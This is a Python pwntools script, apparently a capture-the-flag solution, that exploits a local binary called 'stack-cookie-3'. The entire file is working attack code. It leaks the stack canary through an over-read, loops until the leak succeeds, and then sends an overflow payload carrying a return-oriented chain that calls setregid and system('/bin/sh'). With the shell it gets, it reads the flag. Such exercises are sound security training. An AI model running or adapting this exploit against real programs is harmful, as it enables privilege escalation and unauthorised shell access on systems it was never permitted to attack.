from pwn import *
import re

context.arch = "amd64"
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

libc_base = 0x7ffff79e2000
binary_base = 0x555555554000

offset = 136
canary = b""

# Loops until a working canary is found
while True:

    io = process('./stack-cookie-3')

    # Timeouts to prevent the loop from hanging
    io.sendlineafter(b"read?", b"137", timeout = 2)
    io.sendline(b"A" * offset)
    io.recvuntil(b"Hello " + b"A" * offset + b"\n", timeout = 2)

    leak = io.recvuntil(b"!", timeout = 2)

    # Skip this attempt if leak is too short
    if len(leak) < 7:
        io.close()
        continue

    # Canary always starts with 0x00
    canary = b"\x00" + leak[:7]
    print(canary.hex())

    # Finding addresses of functions
    setregid_addr = libc_base + libc.symbols['setregid']
    system_addr = libc_base + libc.symbols['system']
    exit_addr = libc_base + libc.symbols['exit']
    bin_sh_addr = libc_base + next(libc.search(b'/bin/sh'))

    # binary base + offsets needed for gadgets
    pop_pop = binary_base + 0xae1
    pop = binary_base + 0xae3
    ret = binary_base + 0x9a7

    payload = b"A" * offset # reach canary
    payload += canary
    payload += b"B" * 8 # overwrite rbp

    # Different order becasue 64 bit (register first compared to stack first in 32 bit)
    payload += p64(pop)
    payload += p64(40205)
    payload += p64(pop_pop)
    payload += p64(40205)
    payload += p64(0) # Junk for second pop
    payload += p64(setregid_addr)

    payload += p64(ret)
    payload += p64(pop)
    payload += p64(bin_sh_addr)
    payload += p64(system_addr)

    io.sendlineafter(b"read?", str(len(payload)).encode())
    io.send(payload)
    msg = io.recvuntil(b"!", timeout = 2)
    if b"!" not in msg:
        io.close()
        continue
    sleep(0.5)
    io.sendline(b"cat flag")
    flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
    if flag:
        print(flag.decode())
        break
    io.close()
